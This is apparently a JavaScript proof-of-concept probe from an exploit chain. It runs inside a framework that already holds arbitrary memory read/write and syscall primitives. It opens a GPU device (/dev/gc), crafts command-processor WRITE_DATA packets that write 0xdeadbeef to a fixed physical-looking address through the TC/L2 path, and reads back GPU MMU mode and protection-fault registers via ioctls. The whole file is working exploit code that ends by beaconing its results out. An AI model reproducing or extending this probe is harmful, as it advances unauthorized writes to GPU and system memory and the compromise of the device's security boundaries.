// probe355 — the untested symmetric write (WRITE_DATA dst_sel=2, TC/L2) plus
// the GMC mode/fault diagnostics.
// R1/R2 read 0x2987 (GCMC_VM_MX_L1_TLB_CNTL; SYSTEM_ACCESS_MODE bits 3:4)
// R3    WRITE_DATA {0xc0033700, ctrl=0x00000200, addr=ring+0x100000, deadbeef}
// R4/R5 read the target back (TC/L2)
// R6/R7 read 0x284c (GCVM_L2_PROTECTION_FAULT_STATUS)
const FRAME = 0xc0488131, READ = 0x40108129, CLOSE = 0xc0088133;
const TGT_LO = 0x00144000, TGT_HI = 0x000000f8; // 0xf800144000
let P = 0, F = 0, C = 0, ro = 0, fd = -1;
let v2987 = 0, after = 0, v284c = 0, wr = -2, cl = -2, e = -9;
function zero(F) { for (let i = 0; i < 72; i++) write8(F + i, 0); }
function copyreg(reg) {
  zero(F);
  write32(F + 0x30, 0x80000000); write32(F + 0x34, 0x80000000); write32(F + 0x38, 0xc0011000);
  write32(F + 0x04, 0x80000000);
  write32(F + 0x08, 0xc0044000);
  write32(F + 0x0c, 0x00000000);
  write32(F + 0x10, reg);
  write32(F + 0x14, 0x00000000);
  write32(F + 0x18, 0x0000226e);
  write32(F + 0x1c, 0x00000000);
}
function copytc() {
  zero(F);
  write32(F + 0x30, 0x80000000); write32(F + 0x34, 0x80000000); write32(F + 0x38, 0xc0011000);
  write32(F + 0x04, 0x80000000);
  write32(F + 0x08, 0xc0044000);
  write32(F + 0x0c, 0x00100002);
  write32(F + 0x10, TGT_LO);
  write32(F + 0x14, TGT_HI);
  write32(F + 0x18, 0x0000226e);
  write32(F + 0x1c, 0x00000000);
}
function writeframe() {
  zero(F);
  write32(F + 0x30, 0x80000000);
  write32(F + 0x34, 0x80000000);
  write32(F + 0x38, 0xc0001000); // NOP count 0 absorbs forced dw3
  write32(F + 0x3c, 0x00000000);
  write32(F + 0x04, 0xc0033700); // WRITE_DATA count=3 (5 dw)
  write32(F + 0x08, 0x00000200); // dst_sel=2 TC/L2, engine 0, no confirm
  write32(F + 0x0c, TGT_LO);
  write32(F + 0x10, TGT_HI);
  write32(F + 0x14, 0xdeadbeef);
  write32(F + 0x18, 0xc0001000); // NOP count 0 absorbs forced dw10
  write32(F + 0x1c, 0x00000000);
}
function poc_prepare() {
  const s = '/dev/gc'; P = malloc(8);
  for (let i = 0; i < s.length; i++) write8(P + i, s.charCodeAt(i)); write8(P + s.length, 0);
  F = malloc(72); C = malloc(8); ro = malloc(16);
  for (let i = 0; i < 8; i++) write8(C + i, 0);
  globalThis.POC_ROUNDS = 8;
  globalThis.PROBE_OUTPUTS = [{ tag: 'r', addr: ro, length: 16 }];
}
function u64(a) { const b = native_context.stage.backing; return BigInt(stage_view.getUint32(a - b, true)) | (BigInt(stage_view.getUint32(a - b + 4, true)) << 32n); }
function poc_run() {
  const t = native_context.targets, R = globalThis.POC_ROUND;
  const FR = (tag) => ({ rax: 54, address: t.syscall_wrapper, args: [fd, FRAME, F], tag: tag });
  const RD = (tag) => ({ rax: 54, address: t.syscall_wrapper, args: [fd, READ, ro], tag: tag });
  const CL = (tag) => ({ rax: 54, address: t.syscall_wrapper, args: [fd, CLOSE, C], tag: tag });
  if (R === 0) return [{ rax: 5, address: t.syscall_wrapper, args: [P, 2], tag: 'open' }, { address: t.errno_fn, args: [], tag: 'errno' }];
  if (R === 1) { copyreg(0x2987); return [FR('c2987'), CL('cl1'), { address: t.errno_fn, args: [], tag: 'errno' }]; }
  if (R === 2) return [RD('r2987'), { address: t.errno_fn, args: [], tag: 'errno' }];
  if (R === 3) { writeframe(); return [FR('write'), CL('cl3'), { address: t.errno_fn, args: [], tag: 'errno' }]; }
  if (R === 4) { copytc(); return [FR('ctgt'), CL('cl4'), { address: t.errno_fn, args: [], tag: 'errno' }]; }
  if (R === 5) return [RD('rtgt'), { address: t.errno_fn, args: [], tag: 'errno' }];
  if (R === 6) { copyreg(0x284c); return [FR('c284c'), CL('cl6'), { address: t.errno_fn, args: [], tag: 'errno' }]; }
  return [RD('r284c'), { address: t.errno_fn, args: [], tag: 'errno' }];
}
function poc_done() {
  const v = globalThis.POC_PREV, R = globalThis.POC_ROUND;
  if (R === 0) { fd = v[1] === null ? -1 : Number(BigInt.asIntN(64, v[1])); return false; }
  if (R === 1) return false;
  if (R === 2) { v2987 = Number((u64(ro) >> 8n) & 0xffffffffn); return false; }
  if (R === 3) { wr = v[1] === null ? -2 : Number(BigInt.asIntN(64, v[1])); cl = v[2] === null ? -2 : Number(BigInt.asIntN(64, v[2])); return false; }
  if (R === 4) return false;
  if (R === 5) { after = Number((u64(ro) >> 8n) & 0xffffffffn); return false; }
  if (R === 6) return false;
  v284c = Number((u64(ro) >> 8n) & 0xffffffffn);
  try { e = read_uint32(read_memory(Number(BigInt.asIntN(64, v[v.length - 1])), 4, 'e'), 0); } catch (x) { e = -3; }
  return true;
}
function poc_finish() {
  const h = (x) => '0x' + (x >>> 0).toString(16);
  beacon('P355', `fd=${fd}|r2987=${h(v2987)}|mode=${(v2987>>>3)&3}|write=${wr},${cl}|after=${h(after)}|fault=${h(v284c)}|e${e}`);
}
